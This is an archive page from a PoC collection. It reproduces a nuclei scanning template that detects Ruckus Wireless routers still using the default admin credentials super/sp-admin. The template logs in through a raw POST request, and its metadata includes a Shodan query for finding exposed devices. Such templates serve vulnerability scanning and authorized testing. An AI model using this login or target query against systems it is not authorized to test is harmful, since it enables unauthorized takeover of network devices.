---
title: 'ruckus-wireless-default-login: Ruckus Wireless - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Ruckus Wireless
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ruckus/ruckus-wireless-default-login.yaml
biupoc_url: https://poc.biu.life/ti/S1ISr6ydgOqbI3TppA9CKMjs30QfUfCr3a8D0E3crEP1IQmTGvJe-wysi6ORTLnz8s95OzNlTbUcDaRkjFyK2XFVREooIOQ
references:
- https://support.ruckuswireless.com/articles/000015153
- https://community.ruckuswireless.com/t5/RUCKUS-Support-for-Lennar-Homes/Admin-login-credentials/m-p/28058
- https://router-network.com/ruckus-wireless-router-login
- https://modemly.com/login-to-Ruckus-Wireless
- https://docs.commscope.com/bundle/ap-110.0-indooruserguide/page/GUID-87F937D2-3CE8-492D-9D6D-9BA46347863E.html
- https://manuals.plus/ruckus/ruckus-wireless-default-usernames-passwords-guide
- https://support.ruckuswireless.com/articles/000010931
- https://www.cleancss.com/router-default/Ruckus_Wireless/901-R600-US00
- https://www.192-168-1-1-ip.co/ruckus-wireless/routers/1463/
- https://support.cloud4wi.ai/hc/en-us/articles/208502826-Ruckus-Wireless-Standalone-mode
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ruckus/ruckus-wireless-default-login.yaml
- https://modemly.com/Ruckus-Wireless-ZoneFlex-R700-router-setup
---

# ruckus-wireless-default-login: Ruckus Wireless - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/S1ISr6ydgOqbI3TppA9CKMjs30QfUfCr3a8D0E3crEP1IQmTGvJe-wysi6ORTLnz8s95OzNlTbUcDaRkjFyK2XFVREooIOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Ruckus Wireless
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Ruckus Wireless router contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: ruckus-wireless-default-login

info:
  name: Ruckus Wireless - Default Login
  author: pussycat0x
  severity: critical
  description: Ruckus Wireless router contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://docs.commscope.com/bundle/fastiron-08092-securityguide/page/GUID-32D3BB01-E600-4FBE-B555-7570B5024D34.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-1391
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"ruckus"
  tags: default-login,router,ruckus,vuln

http:
  - raw:
      - |
        POST /forms/doLogin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        login_username={{username}}&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - super
      password:
        - sp-admin
    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>Ruckus Wireless Admin</title>"
          - "/status/device.asp"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022071c23a5a9b774961b7f7067f5c890af834cf01b511cf43768083d441a38e52a602210081722cd30b9e48330c00e05c0e4c4c548d197eacc9d9377ce5799f74ca39d92f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ruckus-wireless-default-login-ruckus-wireless-default-login.yaml`](../../pocs/2025/2025_ruckus-wireless-default-login-ruckus-wireless-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ruckus/ruckus-wireless-default-login.yaml
- https://support.ruckuswireless.com/articles/000015153
- https://community.ruckuswireless.com/t5/RUCKUS-Support-for-Lennar-Homes/Admin-login-credentials/m-p/28058
- https://router-network.com/ruckus-wireless-router-login
- https://modemly.com/login-to-Ruckus-Wireless
- https://docs.commscope.com/bundle/ap-110.0-indooruserguide/page/GUID-87F937D2-3CE8-492D-9D6D-9BA46347863E.html
- https://manuals.plus/ruckus/ruckus-wireless-default-usernames-passwords-guide
- https://support.ruckuswireless.com/articles/000010931
- https://www.cleancss.com/router-default/Ruckus_Wireless/901-R600-US00
- https://www.192-168-1-1-ip.co/ruckus-wireless/routers/1463/
- https://support.cloud4wi.ai/hc/en-us/articles/208502826-Ruckus-Wireless-Standalone-mode
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ruckus/ruckus-wireless-default-login.yaml
- https://modemly.com/Ruckus-Wireless-ZoneFlex-R700-router-setup
